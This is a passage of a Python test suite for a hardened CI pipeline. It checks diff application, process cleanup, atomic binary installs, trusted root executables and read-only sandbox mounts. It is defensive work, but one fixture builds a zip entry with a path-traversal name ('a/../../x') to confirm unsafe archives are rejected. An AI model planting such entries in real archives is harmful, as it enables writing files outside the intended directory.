    """C1.1: the incremental diff applies to main as merged (17943c7) and yields exactly the proposal sources; the gate,
    permissions, triggers, pins, targets and evidence classification are unchanged."""
    BASE = "17943c79166289b8d3bad39ec0be99b4abd87632"
    def tree(self):
        root = subprocess.run(["git", "-C", HERE, "rev-parse", "--show-toplevel"], capture_output=True, text=True).stdout.strip()
        if subprocess.run(["git", "-C", root, "cat-file", "-e", self.BASE], capture_output=True).returncode != 0: self.skipTest("base commit not in this clone")
        d = tempfile.mkdtemp(); subprocess.run(["git", "init", "-q", d], check=True)
        a = subprocess.run(["git", "-C", root, "archive", self.BASE, ".github"], capture_output=True, check=True).stdout
        subprocess.run(["tar", "-x", "-C", d], input=a, check=True)
        return root, d
    def test_applies_and_matches(self):
        root, d = self.tree()
        before = {f: open(os.path.join(d, f), "rb").read() for f in C1_MAP if os.path.exists(os.path.join(d, f))}
        r = subprocess.run(["git", "apply", os.path.join(HERE, "..", "c1", "C1.1-review.diff")], cwd=d, capture_output=True, text=True); self.assertEqual(r.returncode, 0, r.stderr)
        for dst, src in C1_MAP.items(): self.assertEqual(open(os.path.join(d, dst), "rb").read(), open(os.path.join(HERE, "..", src), "rb").read(), dst)
        changed = sorted(f for f in C1_MAP if before.get(f) != open(os.path.join(d, f), "rb").read())
        self.assertEqual(sorted(set(C1_MAP) - set(before)), [".github/ci/exec_trust.py", ".github/ci/sandbox_fs.py"])
        for keep in (".github/ci-tests/targets.json", ".github/ci/evidence_publish.py", ".github/ci/emulator_runner.py", ".github/ci/ci_targets.py", ".github/ci/lockfile_review.py", ".github/ci/netns_lo_up.py"):
            self.assertNotIn(keep, changed, keep + " unchanged by C1.1")
        for n in FILES:
            old = yaml.safe_load(before[".github/workflows/" + n]); new = yaml.safe_load(open(os.path.join(d, ".github/workflows", n)))
            self.assertEqual(old[True], new[True]); self.assertEqual(old["permissions"], new["permissions"]); self.assertEqual(old["concurrency"], new["concurrency"])
            (oj,), (nj,) = old["jobs"].values(), new["jobs"].values()
            for k in ("if", "permissions", "runs-on", "timeout-minutes"): self.assertEqual(oj[k], nj[k], n + " " + k)
            self.assertEqual([x.get("uses") for x in oj["steps"]], [x.get("uses") for x in nj["steps"]]); self.assertEqual([x.get("if") for x in oj["steps"]], [x.get("if") for x in nj["steps"]])
            self.assertEqual([x.get("with") for x in oj["steps"]], [x.get("with") for x in nj["steps"]], "checkout/upload inputs, retention, artifact name unchanged")
    def test_sha_in_review(self):
        h = hashlib.sha256(open(os.path.join(HERE, "..", "c1", "C1.1-review.diff"), "rb").read()).hexdigest()
        self.assertIn(h, open(os.path.join(HERE, "..", "c1", "C1-REVIEW.md")).read())

class C1Review(unittest.TestCase):
    def test_review_table_current(self):
        t = open(os.path.join(HERE, "..", "c1", "C1-REVIEW.md")).read()
        rows = re.findall(r"^\| `([^`]+)` \| `([^`]+)` \| `([0-9a-f]{64})` \|$", t, re.M)
        self.assertEqual({d: src for d, src, _ in rows}, C1_MAP)
        for d, src, h in rows:
            self.assertEqual(hashlib.sha256(open(os.path.join(HERE, "..", src), "rb").read()).hexdigest(), h, d)
        dh = hashlib.sha256(open(os.path.join(HERE, "..", "c1", "C1-review.diff"), "rb").read()).hexdigest()
        self.assertIn(dh, t, "diff sha256 in the review materials is current")

class Cleanup(unittest.TestCase):
    def test_integration_script_is_opt_in(self):
        env = {k: v for k, v in os.environ.items() if k != "DARTS_CI_INTEGRATION"}
        r = subprocess.run(["bash", os.path.join(HERE, "integration_ci_run.sh")], capture_output=True, text=True, env=env)
        self.assertEqual(r.returncode, 0); self.assertIn("skipped", r.stdout)
    def state(self, names):
        d = tempfile.mkdtemp()
        for n in names: open(os.path.join(d, n), "w").close()
        return d
    @staticmethod
    def fake(pgrep_codes, pkill=0):
        seq = list(pgrep_codes)
        def run(cmd):
            if cmd[0].endswith("pkill"): return pkill
            return seq.pop(0) if len(seq) > 1 else seq[0]
        return run
    def test_verified(self):
        self.assertEqual(CV.verify(self.state(["a.started", "a.clean", "b.started", "b.clean", "a.out"]), run=self.fake([1]), sleep=lambda s: None), [])
        self.assertEqual(CV.verify(self.state(["a.started", "a.clean"]), run=self.fake([0, 0, 1]), sleep=lambda s: None), [], "found, found, then none")
    def test_not_verified(self):
        cases = {"wrapper killed before its cleanup": (["a.started", "a.clean", "b.started"], [1], 0),
                 "process survives": (["a.started", "a.clean"], [0], 0), "nothing started": ([], [1], 0), "only stray marker": (["x.clean"], [1], 0),
                 "pgrep syntax error (2)": (["a.started", "a.clean"], [2], 0), "pgrep fatal (3)": (["a.started", "a.clean"], [3], 0),
                 "pgrep missing (127)": (["a.started", "a.clean"], [127], 0), "pgrep no answer": (["a.started", "a.clean"], [None], 0),
                 "error during polling": (["a.started", "a.clean"], [0, 3], 0), "pkill error": (["a.started", "a.clean"], [1], 2),
                 "pkill no answer": (["a.started", "a.clean"], [1], None)}
        for why, (names, codes, pk) in cases.items():
            p = CV.verify(self.state(names), run=self.fake(codes, pk), sleep=lambda s: None)
            self.assertTrue(p, why)
            if "pgrep" in why or "pkill" in why or "polling" in why: self.assertTrue(any("NOT VERIFIED" in x for x in p), why)
        self.assertTrue(CV.verify(os.path.join(tempfile.mkdtemp(), "missing"), run=self.fake([1]), sleep=lambda s: None))

class CiLib(unittest.TestCase):
    """Revision 26: the shell primitives distinguish pgrep 0 (found) / 1 (none) / other (NOT VERIFIED)."""
    def fake_bin(self, d, name, codes):
        state = os.path.join(d, name + ".n"); open(state, "w").write("0")
        p = os.path.join(d, name)
        open(p, "w").write("#!/bin/bash\nn=$(cat %s); echo $((n+1)) > %s\ncodes=(%s)\ni=$(( n < ${#codes[@]} ? n : ${#codes[@]}-1 ))\nexit ${codes[$i]}\n"
                           % (state, state, " ".join(str(c) for c in codes)))
        os.chmod(p, 0o755); return p
    def sh(self, fn, pgrep, pkill=(0,), marker=None):
        d = tempfile.mkdtemp(); pg = self.fake_bin(d, "pgrep", pgrep); pk = self.fake_bin(d, "pkill", pkill)
        m = marker or os.path.join(d, "x.clean")
        script = 'PGREP=%s; PKILL=%s; POLL_SLEEP=0; . %s; %s; echo "rc=$?"' % (pg, pk, os.path.join(CI, "ci_lib.sh"), fn.replace("MARK", m))
        out = subprocess.run(["bash", "-c", script], capture_output=True, text=True).stdout
        return int(re.search(r"rc=(\d+)", out).group(1)), os.path.exists(m)
    def test_procs_state(self):
        for codes, want in (((1,), 0), ((0,), 1), ((2,), 2), ((3,), 2), ((127,), 2), ((126,), 2), ((141,), 2)):
            self.assertEqual(self.sh("procs_state", codes)[0], want, codes)
    def test_cleanup_marker(self):
        cases = [((1,), (0,), 0, True, "none after kill"), ((0, 0, 1), (0,), 0, True, "found, found, then none"),
                 ((0,), (0,), 1, False, "processes survive"), ((2,), (0,), 2, False, "pgrep error at first poll"),
                 ((0, 0, 3), (0,), 2, False, "pgrep error during polling"), ((0,) * 10 + (3,), (0,), 2, False, "pgrep error at the final check"),
                 ((1,), (2,), 2, False, "pkill error"), ((1,), (127,), 2, False, "pkill missing"), ((1,), (1,), 0, True, "pkill matched nothing")]
        for pg, pk, want, marker, why in cases:
            rc, made = self.sh("cleanup_marker MARK 10", pg, pk)
            self.assertEqual((rc, made), (want, marker), why)
    def test_initial_check_in_ci_run(self):
        s = open(os.path.join(CI, "ci_run.sh")).read()
        i = s.index("procs_state; st=$?"); self.assertLess(s.index('. "$T/ci_lib.sh"'), i)
        block = s[i:s.index("S=/var/lib/darts-ci")]
        self.assertIn('if [ "$st" = 1 ]', block); self.assertIn('if [ "$st" != 0 ]', block)
        self.assertLess(i, s.index(': > "$S/$NAME.started"'), "state checked before anything is started")

class CrossDevice(unittest.TestCase):
    """Revision 30: installation stages on the DESTINATION's filesystem, verifies the staged bytes, publishes
    atomically without overwriting, and leaves nothing partial on failure (independent run: EXDEV with HOME on ext4
    and the destination on tmpfs)."""
    URL = "https://cdn.playwright.dev/builds/chromium/1187/chromium-linux.zip"
    JAR = "https://storage.googleapis.com/firebase-preview-drop/emulator/firebase-database-emulator-v4.11.2.jar"
    def entry_file(self, data, dest=".cache/firebase/emulators/firebase-database-emulator-v4.11.2.jar"):
        return {"name": "database-emulator", "kind": "file", "url": self.JAR, "dest": dest, "sha256": hashlib.sha256(data).hexdigest(), "size": len(data),
                "provenance": {"type": "none", "risk_acceptance": "issue-10#7523748811"}}
    def entry_zip(self, data):
        return {"name": "chromium", "kind": "zip", "url": self.URL, "dest": ".cache/ms-playwright/chromium-1187", "sha256": hashlib.sha256(data).hexdigest(),
                "size": len(data), "provenance": {"type": "none", "risk_acceptance": "issue-10#7523748811"}}
    def leftovers(self, d):
        return sorted(os.path.relpath(os.path.join(b, n), d) for b, ds, fs in os.walk(d) for n in ds + fs if ".darts-stage-" in n or n.startswith("dl-"))
    def test_no_cross_device_rename(self):
        """Old code staged in $HOME and os.replace()d into the destination: EXDEV across filesystems. Now no rename or
        replace ever crosses filesystems: os.replace is not used, and staging is created inside the destination's parent."""
        src = open(os.path.join(CI, "fetch_binaries.py")).read()
        self.assertNotIn("os.replace(", src); self.assertNotIn('expanduser("~"))', src.split("def download")[1].split("def safe_unzip")[0])
        j = b"JAR"; home = tempfile.mkdtemp(); made = []
        real = tempfile.mkdtemp
        def spy(*a, **k):
            d = real(*a, **k); made.append((k.get("dir"), d)); return d
        fake_home = tempfile.mkdtemp()
        with mock.patch.object(FB.tempfile, "mkdtemp", side_effect=spy), mock.patch.object(FB.os.path, "expanduser", return_value=fake_home):
            quiet(FB.install_one, self.entry_file(j), HOSTS, home, Opener({self.JAR: j}))
        parent = os.path.join(home, ".cache/firebase/emulators")
        self.assertEqual([p for p, _ in made], [parent], "staging created next to the destination")
        self.assertEqual(os.listdir(fake_home), [], "nothing is written to $HOME any more")
        self.assertEqual(open(os.path.join(parent, "firebase-database-emulator-v4.11.2.jar"), "rb").read(), j)
        self.assertEqual(self.leftovers(home), [])
    def test_real_cross_device_if_available(self):
        """If this machine has a second filesystem (e.g. /dev/shm tmpfs vs /tmp), install there with $HOME elsewhere."""
        a = tempfile.mkdtemp()
        cands = [c for c in ("/dev/shm", "/tmp", "/var/tmp", os.path.expanduser("~"), HERE) if os.path.isdir(c) and os.access(c, os.W_OK)]
        other = [c for c in cands if os.stat(c).st_dev != os.stat(a).st_dev]
        if not other: self.skipTest("no second writable filesystem on this machine (the mocked test above still runs)")
        b = other[0]
        home = tempfile.mkdtemp(dir=b); j = b"JAR" * 1000
        try:
            with mock.patch.object(FB.os.path, "expanduser", return_value=a):
                quiet(FB.install_one, self.entry_file(j), HOSTS, home, Opener({self.JAR: j}))
            self.assertEqual(open(os.path.join(home, ".cache/firebase/emulators/firebase-database-emulator-v4.11.2.jar"), "rb").read(), j)
            self.assertEqual(self.leftovers(home), []); self.assertEqual(os.listdir(a), [])
        finally:
            shutil.rmtree(home)
    def test_zip_published_whole(self):
        z = zipbytes([("chrome-linux64/", b"", stat.S_IFDIR | 0o755), ("chrome-linux64/chrome", b"\x7fELF", stat.S_IFREG | 0o755)])
        home = tempfile.mkdtemp(); quiet(FB.install_one, self.entry_zip(z), HOSTS, home, Opener({self.URL: z}))
        d = os.path.join(home, ".cache/ms-playwright/chromium-1187")
        self.assertTrue(os.access(os.path.join(d, "chrome-linux64/chrome"), os.X_OK)); self.assertTrue(os.path.exists(os.path.join(d, FB.MARKER)))
        self.assertEqual(self.leftovers(home), [])
    def failing(self, e, op, home=None, patches=()):
        home = home or tempfile.mkdtemp()
        ctx = contextlib.ExitStack()
        for t, attr, v in patches: ctx.enter_context(mock.patch.object(t, attr, v))
        with ctx, self.assertRaises(FB.Bad) as c: quiet(FB.install_one, e, HOSTS, home, op)
        self.assertFalse(os.path.lexists(os.path.join(home, e["dest"])), "destination absent after failure")
        self.assertEqual(self.leftovers(home), [], "staging and partial files removed")
        return c.exception.code
    def test_failure_paths(self):
        j = b"JAR"
        self.assertEqual(self.failing(self.entry_file(j), Opener({self.JAR: j + b"x"})), 1, "download mismatch")
        self.assertEqual(self.failing(self.entry_file(j), Opener({self.JAR: j}), patches=[(FB, "sha256_file", lambda p: ("0" * 64, 3))]), 1, "staged bytes changed")
        self.assertEqual(self.failing(self.entry_file(j), Opener({self.JAR: j}), patches=[(FB.os, "link", mock.Mock(side_effect=FileExistsError(17, "exists")))]), 2,
                         "destination appeared: not overwritten")
        self.assertEqual(self.failing(self.entry_file(j), Opener({self.JAR: j}), patches=[(FB.os, "link", mock.Mock(side_effect=OSError(18, "EXDEV")))]), 2,
                         "a cross-device publication error fails closed")
        bad = zipbytes([("a/../../x", b"x", stat.S_IFREG | 0o644)])
        self.assertEqual(self.failing(self.entry_zip(bad), Opener({self.URL: bad})), 1, "unsafe archive")
        z = zipbytes([("a", b"x", stat.S_IFREG | 0o644)])
        self.assertEqual(self.failing(self.entry_zip(z), Opener({self.URL: z}), patches=[(FB.os, "rename", mock.Mock(side_effect=OSError(18, "EXDEV")))]), 2)
        class Broken:
            status = 200
            def getheader(s, k): return None
            def read(s, n): raise OSError(104, "connection reset")
            def close(s): pass
        with self.assertRaises(OSError): quiet(FB.install_one, self.entry_file(j), HOSTS, tempfile.mkdtemp(), lambda url: Broken())
        home = tempfile.mkdtemp()
        with self.assertRaises(OSError): quiet(FB.install_one, self.entry_file(j), HOSTS, home, lambda url: Broken())
        self.assertEqual(self.leftovers(home), [], "partial download removed after a mid-stream error")
    def test_no_overwrite_before_download(self):
        j = b"JAR"; home = tempfile.mkdtemp(); d = os.path.join(home, ".cache/firebase/emulators"); os.makedirs(d)
        open(os.path.join(d, "firebase-database-emulator-v4.11.2.jar"), "wb").write(b"old"); op = Opener({self.JAR: j})
        with self.assertRaises(FB.Bad) as c: FB.install_one(self.entry_file(j), HOSTS, home, op)
        self.assertEqual(c.exception.code, 2); self.assertEqual(op.calls, []); self.assertEqual(open(os.path.join(d, "firebase-database-emulator-v4.11.2.jar"), "rb").read(), b"old")
    def test_hash_only_downloads_write_nothing(self):
        fake_home = tempfile.mkdtemp(); c = {"name": "chromium", "kind": "zip", "url": self.URL, "dest": ".cache/ms-playwright/chromium-1", "provenance": {"type": "none", "risk_acceptance": None}}
        with mock.patch.object(FB.os.path, "expanduser", return_value=fake_home):
            quiet(FB.candidates, [c], HOSTS, requester=Opener({self.URL: b"z"}))
            path, *_ = FB.download(self.URL, HOSTS, Opener({self.URL: b"z"}))
        self.assertIsNone(path); self.assertEqual(os.listdir(fake_home), [])

class ExecTrust(unittest.TestCase):
    """C1.1 P3: root execution closure: symlink chains, ownership/mode of every directory and target, loader and libraries."""
    D, F, L = stat.S_IFDIR | 0o755, stat.S_IFREG | 0o755, stat.S_IFLNK | 0o777
    def fs(self, extra=None):
        e = {"/": (self.D, 0), "/usr": (self.D, 0), "/usr/bin": (self.D, 0), "/etc": (self.D, 0), "/etc/alternatives": (self.D, 0),
             "/usr/bin/python3": (self.L, 0, "/etc/alternatives/python3"), "/etc/alternatives/python3": (self.L, 0, "../../usr/bin/python3.12"),
             "/usr/bin/python3.12": (self.F, 0), "/lib": (self.L, 0, "usr/lib"), "/usr/lib": (self.D, 0), "/usr/lib/libc.so.6": (self.F, 0),
             "/usr/local": (self.D, 0), "/usr/local/bin": (stat.S_IFDIR | 0o777, 0), "/usr/local/bin/python3": (self.F, 1001)}
        e.update(extra or {})
        def lstat(p):
            if p not in e: raise FileNotFoundError(p)
            v = e[p]; return mock.Mock(st_mode=v[0], st_uid=v[1], st_nlink=1)
        def readlink(p): return e[p][2]
        return lstat, readlink
    def test_symlink_chain_followed_inside_trusted_dirs(self):
        l, r = self.fs()
        final, seen = XT.check_file("/usr/bin/python3", l, r)
        self.assertEqual(final, "/usr/bin/python3.12"); self.assertIn("/etc/alternatives/python3", seen)
        self.assertEqual(XT.check_file("/lib/libc.so.6", l, r)[0], "/usr/lib/libc.so.6", "/lib -> usr/lib (root-owned link) is followed")
    def test_failures(self):
        cases = {"link owned by a user": {"/etc/alternatives/python3": (self.L, 1001, "../../usr/bin/python3.12")},
                 "chain through a writable dir": {"/etc/alternatives": (stat.S_IFDIR | 0o777, 0)},
                 "group-writable target": {"/usr/bin/python3.12": (stat.S_IFREG | 0o775, 0)},
                 "target owned by a user": {"/usr/bin/python3.12": (self.F, 1001)},
                 "target not a regular file": {"/usr/bin/python3.12": (stat.S_IFIFO | 0o755, 0)},
                 "directory owned by a user": {"/usr/bin": (self.D, 1001)},
                 "link into the hosted 0777 /usr/local/bin": {"/etc/alternatives/python3": (self.L, 0, "/usr/local/bin/python3")},
                 "link loop": {"/etc/alternatives/python3": (self.L, 0, "/usr/bin/python3")}}
        for why, extra in cases.items():
            l, r = self.fs(extra)
            with self.assertRaises(XT.Bad, msg=why): XT.check_file("/usr/bin/python3", l, r)
        l, r = self.fs()
        with self.assertRaises(XT.Bad): XT.check_file("/usr/bin/missing", l, r)
        with self.assertRaises(XT.Bad): XT.check_file("relative/path", l, r)
        def deny(p): raise PermissionError(13, "x")
        with self.assertRaises(XT.Unknown): XT.check_file("/usr/bin/python3", deny, r)
    def test_libs_parsing_and_missing_library(self):
        out = "\tlinux-vdso.so.1 (0x00007)\n\tlibc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007)\n\t/lib64/ld-linux-x86-64.so.2 (0x00007)\n"
        run = lambda *a, **k: mock.Mock(returncode=0, stdout=out)
        self.assertEqual(XT.elf_libs("/usr/bin/x", "/lib64/ld", run), ["/lib/x86_64-linux-gnu/libc.so.6", "/lib64/ld-linux-x86-64.so.2"])
        with self.assertRaises(XT.Bad): XT.elf_libs("/usr/bin/x", "/lib64/ld", lambda *a, **k: mock.Mock(returncode=0, stdout="\tlibz.so.1 => not found\n"))
        with self.assertRaises(XT.Unknown): XT.elf_libs("/usr/bin/x", "/lib64/ld", lambda *a, **k: mock.Mock(returncode=127, stdout=""))
        if os.path.exists("/usr/bin/bash"): self.assertTrue((XT.elf_interp("/usr/bin/bash") or "").startswith("/"), "PT_INTERP parsed from a real ELF")
        self.assertIsNone(XT.elf_interp(os.path.join(CI, "exec_trust.py")))
    def test_verify_is_stat_only(self):
        c = XT.compute() if os.stat("/usr/bin").st_uid == 0 else None
        if c is None: self.skipTest("no root-owned /usr/bin")
        with mock.patch.object(XT.subprocess, "run", side_effect=AssertionError("verify executed something")):
            XT.verify(c)
        self.assertTrue(any(f.endswith(("libc.so.6",)) for f in c["files"]), "libraries are part of the closure")
        self.assertTrue(c["trees"], "Python -I -S stdlib directories are part of the closure")
        with self.assertRaises(XT.Unknown): XT.verify({"version": 1, "files": [], "trees": []})
        bad = dict(c); bad["files"] = c["files"] + ["/tmp"]
        with self.assertRaises(XT.Bad): XT.verify(bad)
    def test_cli_and_root_list(self):
        rc, out = quiet(XT.main, ["--bogus"]); self.assertEqual(rc, 2)
        rc, out = quiet(XT.main, ["--verify", "/nonexistent.json"]); self.assertEqual(rc, 2); self.assertIn("UNVERIFIED", out)
        for prog in ("/usr/bin/sudo", "/usr/bin/bash", "/usr/bin/python3", "/usr/bin/setpriv", "/usr/bin/env", "/usr/bin/timeout", "/usr/bin/unshare",
                     "/usr/bin/mount", "/usr/bin/pgrep", "/usr/bin/pkill", "/usr/bin/cat", "/usr/bin/stat"):
            self.assertIn(prog, XT.ROOT_EXECS)
        self.assertFalse([p for p in XT.ROOT_EXECS if not p.startswith("/usr/bin/")], "only /usr/bin programs, never /usr/local")

MI_GOOD = """22 1 8:1 / / ro,relatime - ext4 /dev/root rw
23 22 0:5 / /proc rw,nosuid - proc proc rw
24 23 0:6 / /proc/sys/fs/binfmt_misc ro,relatime - binfmt_misc binfmt_misc rw
25 22 0:7 / /dev ro,nosuid - devtmpfs udev rw
26 25 0:8 / /dev/shm rw,nosuid,nodev - tmpfs tmpfs rw
27 22 0:9 / /tmp rw,nosuid,nodev - tmpfs tmpfs rw
28 22 0:10 / /var/tmp rw,nosuid,nodev - tmpfs tmpfs rw
29 22 8:1 /home/darts-test /home/darts-test rw,nosuid,nodev - ext4 /dev/root rw
30 22 0:11 / /opt\\040x ro - tmpfs tmpfs rw
"""
def vis_last(text):
    """Fixture helper: the visible mount id per path when no mount was moved (stacked mounts are created later)."""
    v = {}
    for r in SF.parse_mountinfo(text): v[r[0]] = r[5]
    return v
class SandboxFs(unittest.TestCase):
    """C1.1 P4 + R3 D2: every writable entry (visible or hidden) is allowlisted; the visible mount is identified by id."""
    def rows(self, t): return SF.parse_mountinfo(t)
    def chk(self, t, mode="online", visible=None): return SF.check(self.rows(t), mode, "/home/darts-test", vis_last(t) if visible is None else visible)
    def test_good(self):
        self.assertEqual(self.chk(MI_GOOD), [])
        self.assertIn("/opt x", [r[0] for r in self.rows(MI_GOOD)], "octal escapes in mount points decoded")
        off = MI_GOOD + "31 22 0:12 / /run rw,nosuid,nodev - tmpfs tmpfs rw\n"
        self.assertEqual(self.chk(off, "offline"), [])
        self.assertTrue(self.chk(off, "online"), "/run writable only offline")
    def test_normal_construction_stacked_ro_under_allowlist(self):
        """R3 regression (normal construction): the original /tmp made read-only, the fresh tmpfs stacked on top."""
        t = MI_GOOD.replace("27 22 0:9 / /tmp rw,nosuid,nodev - tmpfs tmpfs rw\n", "27 22 8:1 /tmp /tmp ro,relatime - ext4 /dev/root rw\n50 27 0:9 / /tmp rw,nosuid,nodev - tmpfs tmpfs rw\n")
        self.assertEqual(self.chk(t), [])
    def test_hidden_or_moved_writable_mounts(self):
        """R3 D2 regressions: a writable entry is a problem whether visible, stacked under another, or moved."""
        hidden = MI_GOOD + "42 22 0:21 / /usr/local/bin rw - tmpfs tmpfs rw\n43 22 0:22 / /usr/local/bin ro - tmpfs tmpfs rw\n"
        self.assertIn("writable mount outside the allowlist", self.chk(hidden), "hidden (stacked-under) writable mount outside the allowlist")
        # mount --move: the writable mount keeps its OLDER id and is listed first, yet it is the one the kernel resolves
        moved = MI_GOOD + "85 22 0:30 / /srv/x rw - ext4 /dev/sdb rw\n87 22 0:31 / /srv/x ro - tmpfs tmpfs rw\n"
        self.assertIn("writable mount outside the allowlist", self.chk(moved, visible=dict(vis_last(moved), **{"/srv/x": "85"})))
        # moved mount AT an allowlisted path: last entry is the good tmpfs, but the kernel resolves the older ext4 one
        mt = MI_GOOD.replace("27 22 0:9 / /tmp rw,nosuid,nodev - tmpfs tmpfs rw\n", "60 22 8:1 /var/x /tmp rw - ext4 /dev/root rw\n27 22 0:9 / /tmp rw,nosuid,nodev - tmpfs tmpfs rw\n")
        self.assertTrue(self.chk(mt, visible=dict(vis_last(mt), **{"/tmp": "60"})), "visible /tmp identified by id, not by order")
        self.assertIn("unexpected writable mount at an allowlisted path", self.chk(mt), "a hidden non-tmpfs writable entry at /tmp is refused too")
        # visibility unknown -> fail closed
        self.assertIn("visible mount could not be identified", self.chk(MI_GOOD, visible={}))
        v = vis_last(MI_GOOD); v["/tmp"] = "29"
        self.assertIn("visible mount could not be identified", self.chk(MI_GOOD, visible=v), "an id that belongs to another path")
        ro_root_hidden_rw = MI_GOOD + "70 1 8:1 / / rw - ext4 /dev/root rw\n"
        self.assertIn("writable mount outside the allowlist", self.chk(ro_root_hidden_rw, visible=dict(vis_last(MI_GOOD))))
    def test_visible_mounts_real(self):
        v = SF.visible_mounts(["/", "/proc", "/nonexistent-path-for-test"])
        ids = {r[0]: r[5] for r in SF.parse_mountinfo(open("/proc/self/mountinfo").read())}
        self.assertIn("/", v); self.assertNotIn("/nonexistent-path-for-test", v)
        self.assertIn(v["/proc"], [r[5] for r in SF.parse_mountinfo(open("/proc/self/mountinfo").read()) if r[0] == "/proc"])
    def test_bad(self):
        cases = {"nested writable mount": MI_GOOD + "40 22 0:20 / /usr/local/bin rw - tmpfs tmpfs rw\n",
                 "writable mount under the home bind's parent": MI_GOOD + "41 22 8:1 /home /home rw - ext4 /dev/root rw\n",
                 "root writable": MI_GOOD.replace("/ / ro,relatime", "/ / rw,relatime"),
                 "shared propagation": MI_GOOD.replace("/ / ro,relatime -", "/ / ro,relatime shared:1 -"),
                 "slave propagation": MI_GOOD.replace("/tmp rw,nosuid,nodev -", "/tmp rw,nosuid,nodev master:3 -"),
                 "tmp not tmpfs (persistent)": MI_GOOD.replace("0:9 / /tmp rw,nosuid,nodev - tmpfs tmpfs", "8:1 /tmp /tmp rw,nosuid,nodev - ext4 /dev/root"),
                 "allowlisted home missing": "\n".join(l for l in MI_GOOD.splitlines() if "/home/darts-test" not in l),
                 "home bound from elsewhere": MI_GOOD.replace("8:1 /home/darts-test /home/darts-test", "8:1 /usr/local /home/darts-test"),
                 "proc replaced": MI_GOOD.replace("- proc proc", "- tmpfs tmpfs")}
        for why, t in cases.items():
            self.assertTrue(self.chk(t), why)
        with self.assertRaises(ValueError): SF.parse_mountinfo("garbage line without separator")
    def test_refusals(self):
        self.assertFalse(SF.own_mount_ns(str(os.stat("/proc/self/ns/mnt").st_ino)), "same namespace as the caller: refused")
        self.assertFalse(SF.own_mount_ns("notanumber"))
        self.assertEqual(SF.main(["online", "/etc", "1"]), 1); self.assertEqual(SF.main([]), 1)
        if os.geteuid() == 0:
            rc, out = quiet(SF.main, ["online", "/home/x", str(os.stat("/proc/self/ns/mnt").st_ino)])
            self.assertEqual(rc, 1); self.assertIn("REFUSED (not in a private mount namespace)", out)
        src = open(os.path.join(CI, "sandbox_fs.py")).read()
        self.assertIn('setattr_("/", set_=ATTR_RDONLY, recursive=True)', src, "recursive, atomic read-only (mount_setattr AT_RECURSIVE)")
        self.assertLess(src.index("mount propagation not private"), src.index('setattr_("/", set_=ATTR_RDONLY'), "refuses BEFORE changing anything")

class ReadOnlyCheck(unittest.TestCase):
    """C1.1 I15 (both modes) with fakes: each property is detected; inconclusive is never PASS."""
    def run_(self, **kw):
        r = IC.R(); a = dict(mountinfo=MI_GOOD, create=lambda d: errno.EROFS if d not in ("/tmp", "/var/tmp", "/dev/shm", "/home/darts-test") else None,
                             remount=lambda: errno.EPERM, userns=lambda: 0, alias=lambda: False); a.update(kw)
        if "visible" not in a: a["visible"] = lambda paths, _t=a["mountinfo"]: (vis_last(_t) if "-" in _t else {})
        with mock.patch.object(IC.os.path, "isdir", return_value=True): IC.check_readonly(r, "/home/darts-test", False, **a)
        return r.rows
    def test_all_pass(self):
        rows = self.run_(); self.assertEqual({s for s, _ in rows}, {"PASS"}); self.assertEqual(len(rows), 6)
    def test_each_failure(self):
        def has(rows, st, frag): return any(s == st and frag in w for s, w in rows)
        self.assertTrue(has(self.run_(mountinfo=MI_GOOD + "40 22 0:20 / /usr/local/bin rw - tmpfs tmpfs rw\n"), "FAIL", "only the allowlisted mounts"))
        self.assertTrue(has(self.run_(create=lambda d: None), "FAIL", "shared paths refuse writes"))
        self.assertTrue(has(self.run_(create=lambda d: errno.EIO if d == "/opt" else (None if d in ("/tmp", "/var/tmp", "/dev/shm", "/home/darts-test") else errno.EROFS)), "UNVERIFIED", "shared paths"))
        self.assertTrue(has(self.run_(create=lambda d: errno.EROFS), "FAIL", "allowlisted paths writable"))
        self.assertTrue(has(self.run_(remount=lambda: None), "FAIL", "remount refused"))
        self.assertTrue(has(self.run_(remount=lambda: -1), "UNVERIFIED", "remount refused"))
        self.assertTrue(has(self.run_(userns=lambda: 1), "FAIL", "locked against new user namespaces"))
        self.assertTrue(has(self.run_(userns=lambda: 2), "UNVERIFIED", "locked against new user namespaces"))
        self.assertTrue(has(self.run_(alias=lambda: True), "FAIL", "writable alias")); self.assertTrue(has(self.run_(alias=lambda: None), "UNVERIFIED", "writable alias"))
        self.assertTrue(has(self.run_(mountinfo="garbage"), "UNVERIFIED", "mount table malformed"))
    def test_userns_child_never_continues(self):
        """R3 D1 regression: an unexpected exception in the forked child ends it as inconclusive (2); only the parent returns."""
        if not hasattr(os, "fork"): self.skipTest("no fork")
        rfd, wfd = os.pipe()
        parent = os.getpid()
        def boom(): raise RuntimeError("unexpected")
        with mock.patch.object(IC, "_userns_child", boom):
            rc = IC._userns()
            os.write(wfd, b"%d\n" % os.getpid())
            if os.getpid() != parent: os._exit(99)          # only reached if the child continued (the old defect)
        os.close(wfd); seen = os.read(rfd, 4096).decode().split(); os.close(rfd)
        self.assertEqual(rc, 2, "unexpected exception -> inconclusive")
        self.assertEqual(seen, [str(parent)], "the child never continued into the parent's code")
    def test_required_in_both_modes(self):
        d = tempfile.mkdtemp(); p = os.path.join(d, "iso.json"); json.dump({"runner_uid": 1001, "deny": ["/x"], "trees": ["/y"]}, open(p, "w"))
        names = ["check_env", "check_identity", "check_processes", "check_denied", "check_docker", "check_cred_files", "check_trees", "check_trusted", "check_offline", "check_sinkhole", "check_metadata"]
        for offline in (False, True):
            patches = [mock.patch.object(IC, n, lambda r, *a, _n=n: r.add("PASS", IC.CHECK_LABELS[_n] + " ok")) for n in names] + [mock.patch.object(IC, "check_readonly", lambda r, *a: None)]
            for x in patches: x.start()
            try:
                rc, out = quiet(IC.main, ["--config", p] + (["--offline"] if offline else []))
                self.assertEqual(rc, 2, "I15 never reported -> UNVERIFIED"); self.assertIn("I0 not every check reported", out)
            finally:
                for x in patches: x.stop()
        self.assertEqual(IC.TRUSTED, "/usr/lib/darts-ci")

class C11Static(unittest.TestCase):
    """C1.1 P1/P3: one tool location everywhere; every privileged or post-sandbox command by absolute path; -I -S."""
    def c1_files(self): return [os.path.join(HERE, "..", src) for src in C1_MAP.values()]
    def test_no_opt_and_one_location(self):
        for f in self.c1_files():
            t = open(f).read(); self.assertNotIn("/opt/darts-ci", t, f)
        self.assertIn("T=/usr/lib/darts-ci;", open(os.path.join(CI, "ci_run.sh")).read()); self.assertIn("T=/usr/lib/darts-ci;", open(os.path.join(CI, "ci_sandbox.sh")).read())
    def test_absolute_commands_in_workflows(self):
        for n in FILES:
            for s in steps(n):
                for line in [l.strip() for l in s.get("run", "").splitlines() if l.strip()]:
